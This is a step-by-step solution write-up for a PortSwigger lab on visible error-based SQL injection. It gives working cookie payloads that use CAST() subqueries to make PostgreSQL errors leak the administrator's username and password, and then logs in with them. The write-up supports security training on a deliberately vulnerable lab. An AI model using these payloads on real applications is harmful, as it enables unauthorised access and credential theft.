[Lab: Visible error-based SQL injection](https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based)  


## Steps to Solve

### 1. Identify SQL Injection
- Open the lab using Burp Suite.
- Find the `TrackingId` cookie in HTTP history.
- Send the request to Repeater.
- Append `'` to the cookie and observe the SQL error.

### 2. Fix the Query
Use SQL comments to remove the remaining query:

```sql
ogAZZfxtOKUELbuJ'--
```

### 3. Test SQL Injection
Test a subquery with `CAST()`:

```sql
ogAZZfxtOKUELbuJ' AND 1=CAST((SELECT 1) AS int)--
```

No error indicates valid SQL syntax.

### 4. Retrieve the Username
Remove the original cookie value to avoid the character limit:

```sql
' AND CAST((SELECT username FROM users LIMIT 1) AS bool)--  
```

The error reveals the username: `administrator`.

### 5. Retrieve the Password
Change the selected column:

```sql
' AND CAST((SELECT password FROM users LIMIT 1) AS bool)--  
```

The database error reveals the administrator's password : `0iuib2mlzg7geqafrc0s`.

### 6. Log in
Log in using the `administrator` username and extracted password.

## Key Takeaways
- Error-Based SQL Injection
- PostgreSQL error messages
- `CAST()` and `LIMIT`
- Data extraction through database errors

**Tools:** Burp Suite (Proxy, Repeater)
